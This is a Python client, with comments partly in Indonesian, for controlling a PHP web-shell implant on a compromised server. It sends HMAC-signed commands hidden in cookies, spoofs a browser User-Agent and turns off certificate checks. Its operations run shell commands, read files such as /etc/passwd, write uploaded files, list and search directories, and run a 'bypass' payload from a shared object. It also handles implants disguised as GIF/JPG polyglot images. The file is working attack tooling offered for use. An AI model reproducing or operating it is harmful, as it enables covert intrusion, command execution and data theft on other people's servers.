#!/usr/bin/env python3
"""Client for the PHP implant: signs a request and prints the response.

    python client.py -u https://host/decept.php -k decept.key probe
    python client.py -u https://host/decept.php -k decept.key exec "id; uname -a"
    python client.py -u https://host/decept.php -k decept.key read /etc/passwd
    python client.py -u https://host/decept.php -k decept.key write /tmp/x.py --data x.py
    python client.py -u https://host/decept.php -k decept.key ls /var/www
    python client.py -u https://host/decept.php -k decept.key find /var/www
    python client.py -u https://host/decept.php -k decept.key bypass "id" --data bypass.so

Gunakan --gif kalau implan dieksekusi dari file polyglot (.jpg): 15 byte
header GIF dibuang dari respons.
"""
from __future__ import annotations

import argparse
import base64
import hashlib
import hmac
import json
import ssl
import time
import urllib.request
from pathlib import Path

GIF_LEN = 15
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def sign(payload: bytes, key: bytes) -> str:
    return hmac.new(key, payload, hashlib.sha256).hexdigest()[:16]


def send(url: str, key_hex: str, op: str, arg: str = "", data: bytes = b"",
         gif: bool = False, timeout: int = 30) -> bytes:
    body = {"t": int(time.time()), "o": op, "c": arg}
    if data:
        body["d"] = base64.b64encode(data).decode()
    raw = json.dumps(body, separators=(",", ":")).encode()
    payload = base64.urlsafe_b64encode(raw).rstrip(b"=").decode()
    mac = sign(payload.encode(), bytes.fromhex(key_hex))
    req = urllib.request.Request(url, headers={
        "Cookie": f"_p={payload}; _q={mac}",
        "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
        "Accept": "*/*",
    })
    with urllib.request.urlopen(req, timeout=timeout, context=CTX) as r:
        out = r.read()
    return out[GIF_LEN:] if gif and out.startswith(b"GIF89a") else out


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("-u", "--url", required=True)
    ap.add_argument("-k", "--key", required=True)
    ap.add_argument("--gif", action="store_true")
    ap.add_argument("--data", default="", help="file untuk operasi write")
    ap.add_argument("op", choices=["probe", "exec", "read", "write", "ls", "bypass", "find"])
    ap.add_argument("arg", nargs="?", default="")
    args = ap.parse_args()
    key = Path(args.key).read_text().strip() if Path(args.key).exists() else args.key
    op = {"probe": "p", "exec": "e", "read": "r", "write": "w", "ls": "l",
          "bypass": "b", "find": "f"}[args.op]
    data = Path(args.data).read_bytes() if args.data else b""
    out = send(args.url, key, op, args.arg, data, args.gif)
    print(out.decode("utf-8", "replace"))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
